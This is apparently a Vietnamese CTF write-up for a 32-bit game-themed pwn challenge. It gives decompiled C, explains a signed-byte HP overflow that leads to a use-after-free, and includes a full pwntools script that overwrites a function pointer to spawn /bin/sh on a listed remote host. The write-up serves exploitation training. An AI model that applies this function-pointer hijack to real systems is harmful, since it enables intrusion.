# Source
```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  setvbuf(stdout, 0, 2, 0);
  setvbuf(stdin, 0, 2, 0);
  init();
  puts("Welcome to Game NeZha 2: NeZha and NgaoBinh!");
  PlayGame();
  return 0;
}

int PlayGame()
{
  int Choice; // [esp+8h] [ebp-10h]

  while ( 1 )
  {
    while ( 1 )
    {
      puts("Choose Your Hero\n[ 1 ] NgaoBinh\n[ 2 ] NeZha");
      Choice = GetChoice();
      if ( Choice != 1 && Choice != 2 )
        break;
      FightFairy(Choice);
    }
    if ( Choice != 3 )
      break;
    SecretLevel();
  }
  return Choice;
}

int GetChoice()
{
  _DWORD v1[5]; // [esp+0h] [ebp-18h] BYREF

  v1[3] = __readgsdword(20u);
  __isoc99_scanf("%d", v1);                     // bof
  while ( getchar() != 10 )
    ;
  return v1[0];
}

unsigned int __cdecl FightFairy(int choice)
{
  char v1; // al
  int v3; // [esp+1Ch] [ebp-1Ch]
  struct player *player; // [esp+20h] [ebp-18h]
  struct monster *monster; // [esp+24h] [ebp-14h]
  void *v6; // [esp+28h] [ebp-10h]
  unsigned int v7; // [esp+2Ch] [ebp-Ch]

  v7 = __readgsdword(20u);
  player = (struct player *)malloc(16u);
  monster = (struct monster *)malloc(16u);
  v1 = Count++;
  if ( (v1 & 1) != 0 )
  {
    monster->flag = 1;
    monster->hp = 80;
    monster->heal = 4;
    monster->dame = 10;
    monster->ptr = (int (*)())PrintMonsterInfo;
    puts("Vo Luong Tien Ong Has Appeared!");
  }
  else
  {
    monster->flag = 0;
    monster->hp = 50;
    monster->heal = 5;
    monster->dame = 30;
    monster->ptr = (int (*)())PrintMonsterInfo;
    puts("Tien Dong Has Appeared!");
  }
  if ( choice == 1 )
  {
    player->flag = 1;
    player->hp = 42;
    player->mana = 50;
    player->ptr = (int)PrintPlayerInfo;
    v3 = NgaoBinhAttack((int)player, (char *)monster);
  }
  else if ( choice == 2 )
  {
    player->flag = 2;
    player->hp = 50;
    player->mana = 0;
    player->ptr = (int)PrintPlayerInfo;
    v3 = NeZhaAttack((int)player, (char *)monster);
  }
  if ( v3 )
  {
    puts("Well Done Hero! You Killed The Fairy!");
    puts("The World Will Remember You As:");
    v6 = malloc(16u);
    __isoc99_scanf("%16s", v6);
    puts("And The Fairy You Have Defeated Was Called:");
    ((void (__cdecl *)(struct monster *))monster->ptr)(monster);
  }
  else
  {
    puts("\nYou Have Been Defeated!");
  }
  free(player);
  return __readgsdword(0x14u) ^ v7;
}

unsigned int SecretLevel()
{
  char s1[10]; // [esp+2h] [ebp-16h] BYREF
  unsigned int v2; // [esp+Ch] [ebp-Ch]

  v2 = __readgsdword(0x14u);
  printf("Welcome to Secret Level!\nInput Password : ");
  __isoc99_scanf("%10s", s1);
  if ( strcmp(s1, "Nice_Try_But_The_TienOng_Won't_Let_You!") )
  {
    puts("Wrong!\n");
    exit(-1);
  }
  system("/bin/sh");
  return __readgsdword(0x14u) ^ v2;
}

unsigned int __cdecl PrintMonsterInfo(int a1)
{
  unsigned int v2; // [esp+1Ch] [ebp-Ch]

  v2 = __readgsdword(0x14u);
  if ( *(_DWORD *)(a1 + 4) == 1 )
    printf(Str_VoLuongTienOng, *(char *)(a1 + 8));
  else
    printf(Str_TienDong, *(char *)(a1 + 8));
  return __readgsdword(0x14u) ^ v2;
}


int __cdecl NgaoBinhAttack(int a1, char *a2)
{
  int Choice; // [esp+18h] [ebp-10h]

  do
  {
    (*(void (__cdecl **)(char *))a2)(a2);
    (*(void (__cdecl **)(int))(a1 + 12))(a1);
    Choice = GetChoice();
    if ( Choice == 3 )
    {
      if ( *(int *)(a1 + 8) > 24 )
      {
        puts("HolyShield! You Are Temporarily Invincible...");
        printf("But The Fairy Heals %d HP!\n", a2[9]);
        a2[8] += a2[9];
        *(_DWORD *)(a1 + 8) -= 25;
        goto LABEL_11;
      }
LABEL_10:
      puts("Not Enough MP!");
      goto LABEL_11;
    }
    if ( Choice > 3 )
      goto LABEL_11;
    if ( Choice == 1 )
    {
      if ( *(int *)(a1 + 8) > 9 )
      {
        printf("Holy Bolt Deals %d Damage To The Fairy!\n", 20);
        a2[8] -= 20;
        *(_DWORD *)(a1 + 8) -= 10;
        printf("But The Fairy Deals %d Damage To You!\n", *((_DWORD *)a2 + 3));
        *(_DWORD *)(a1 + 4) -= *((_DWORD *)a2 + 3);
        printf("And The Fairy Heals %d HP!\n", a2[9]);
        a2[8] += a2[9];
        goto LABEL_11;
      }
      goto LABEL_10;
    }
    if ( Choice == 2 )
    {
      puts("Clarity! Your Mana Has Been Refreshed");
      *(_DWORD *)(a1 + 8) = 50;
      printf("But The Fairy Deals %d Damage To You!\n", *((_DWORD *)a2 + 3));
      *(_DWORD *)(a1 + 4) -= *((_DWORD *)a2 + 3);
      printf("And The Fairy Heals %d HP!\n", a2[9]);
      a2[8] += a2[9];
    }
LABEL_11:
    if ( *(int *)(a1 + 4) <= 0 )
    {
      free(a2);
      return 0;
    }
  }
  while ( a2[8] > 0 );
  free(a2);
  return 1;
}

unsigned int __cdecl PrintPlayerInfo(_DWORD *a1)
{
  unsigned int v2; // [esp+1Ch] [ebp-Ch]

  v2 = __readgsdword(0x14u);
  if ( *a1 == 1 )
  {
    printf(Str_NgaoBinh, a1[1], a1[2]);
  }
  else if ( *a1 == 2 )
  {
    printf(Str_NeZha, a1[1]);
  }
  return __readgsdword(0x14u) ^ v2;
}

int __cdecl NeZhaAttack(int a1, char *a2)
{
  int Choice; // [esp+18h] [ebp-10h]

  do
  {
    (*(void (__cdecl **)(char *))a2)(a2);
    (*(void (__cdecl **)(int))(a1 + 12))(a1);
    Choice = GetChoice();
    if ( Choice == 1 )
    {
      printf("Crash Deals %d Damage To The Fairy!\n", 20);
      a2[8] -= 20;
      printf("But The Fairy Deals %d Damage To You!\n", *((_DWORD *)a2 + 3));
      *(_DWORD *)(a1 + 4) -= *((_DWORD *)a2 + 3);
      printf("And The Fairy Heals %d HP!\n", a2[9]);
      a2[8] += a2[9];
    }
    else if ( Choice == 2 )
    {
      printf("Frenzy Deals %d Damage To The Fairy!\n", 40);
      a2[8] -= 40;
      puts("But You Also Lose 20 HP...");
      *(_DWORD *)(a1 + 4) -= 20;
      printf("And The Fairy Deals %d Damage To You!\n", *((_DWORD *)a2 + 3));
      *(_DWORD *)(a1 + 4) -= *((_DWORD *)a2 + 3);
      printf("Plus The Fairy Heals %d HP!\n", a2[9]);
      a2[8] += a2[9];
    }
    if ( *(int *)(a1 + 4) <= 0 )
    {
      free(a2);
      return 0;
    }
  }
  while ( a2[8] > 0 );
  free(a2);
  return 1;
}

```

# Problem

Ta thấy rằng đây là 1 chương trình giả lập tựa game . Có hàm tạo quái vật và nhân vật, hàm attack gây thiệt hại theo lượt.

Nhân vật có chỉ số hp và mana, sử dụng mana để gây dame lên quái.

Quái vật có khả năng hồi máu và sẽ đánh sau khi nhân vật đánh.

Nếu người chơi hạ gục được quái vật thì sẽ cho phép nhập 16 bytes name -> có 1 lỗi là UAF.

Tôi đã thử tất cả các phương án chiến thuật nhưng mỗi lượt quái vật đều heal và nhân vật lại mất đi chỉ số rất nhanh.

Vậy làm thế nào để chiến thắng?

# Solve

Ta thấy rằng Tien Dong luôn ra trước và có chỉ số dame rất cao. Nó sẽ biến mất khi giết được player hoăc bị player giết.

Vo Luong Tien Ong thì dame rất nhỏ. Sẽ xuất hiện sau.

NgaoBinh có 1 skill là bất tử trong 1 lượt và tốn 25 mana cho skill này.

NeZha thì không có mana nhưng dame rất to.

Ta chú ý đến việc quái vật chỉ lưu chỉ số máu 1 bytes. Mà 1 bytes max = 0x7f nếu bị quá sẽ bị đổi thành dấu âm.

Vậy ta sẽ lợi dụng Vo Luong Tien Ong có chỉ số máu cao và dame nhỏ cùng với Ngao Binh có thể bất tử để làm cho quái vật heal máu vượt quá giá trị 1 bytes.



B1: Làm cho Vo Luong Tien Ong xuất hiên

```c
def attack_1():
    sla(b'NeZha', b'1')
    sl(b'2')
    sl(b'2')

def attack_2():
    sla(b'NeZha', b'2')
    sl(b'2')
    sl(b'2')

attack_1()
```

B2: DÙng nhân vật Ngao Binh spam chiêu bất tử và hồi mana iên tục để quái vật heal máu.

```c
sla(b'NeZha', b'1')
sl(b'3')
sl(b'3')
sl(b'2')
sl(b'3')
sl(b'3')
sl(b'2')
sl(b'3')
sl(b'3')
sl(b'2')
sl(b'3')
sl(b'3')
```

B3: Quái vật bị đánh bại -> UAF -> Nhập địa chỉ system(/bin/sh) trong hàm SecretLevel 

```c
sl(b'2')

pl = p32(0x08049CB8)
sla(b'As:', pl)
```

# Full Script

```c
#!/usr/bin/python3
from pwn import *

context.binary = exe = ELF('./pwn1', checksec=False)

info = lambda msg: log.info(msg)
sla = lambda msg, data: p.sendlineafter(msg, data)
sa = lambda msg, data: p.sendafter(msg, data)
sl = lambda data: p.sendline(data)
s = lambda data: p.send(data)
slan = lambda msg, num: sla(msg, str(num).encode())
san = lambda msg, num: sa(msg, str(num).encode())
sln = lambda num: sl(str(num).encode())
sn = lambda num: s(str(num).encode())
r = lambda nbytes: p.recv(nbytes)
ru = lambda data: p.recvuntil(data)
rl = lambda : p.recvline()

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript=f'''
        user-pwndbg
        b* 0x8049C77
        b* 0x080498B3
        b* 0x080498D7
        b* 0x08049BD3
        b* 0x08049BF8
        b* 0x08049737
        b* 0x08049748
        b* 0x080494AE
        b* 0x080494BF
        b* 0x080496B8
        b* 0x080496DC
        b* 0x08049C17
        b* 0x0804968D
        b* 0x080498A9
        b* 0x080498C9
        # b* 0x0804944A
        # b* 0x08049A70
        # b* 0x08049B8C
        c
        ''')

if args.REMOTE:
    conn = 'nc 103.197.184.48 13331'.split()
    p = remote(conn[1], int(conn[2]))
else:
    p = process(exe.path)
GDB()


def attack_1():
    sla(b'NeZha', b'1')
    sl(b'2')
    sl(b'2')

def attack_2():
    sla(b'NeZha', b'2')
    sl(b'2')
    sl(b'2')

attack_1()
sla(b'NeZha', b'1')
sl(b'3')
sl(b'3')
sl(b'2')
sl(b'3')
sl(b'3')
sl(b'2')
sl(b'3')
sl(b'3')
sl(b'2')
sl(b'3')
sl(b'3')
GDB()
sl(b'2')

pl = p32(0x08049CB8)
sla(b'As:', pl)

p.interactive()

```
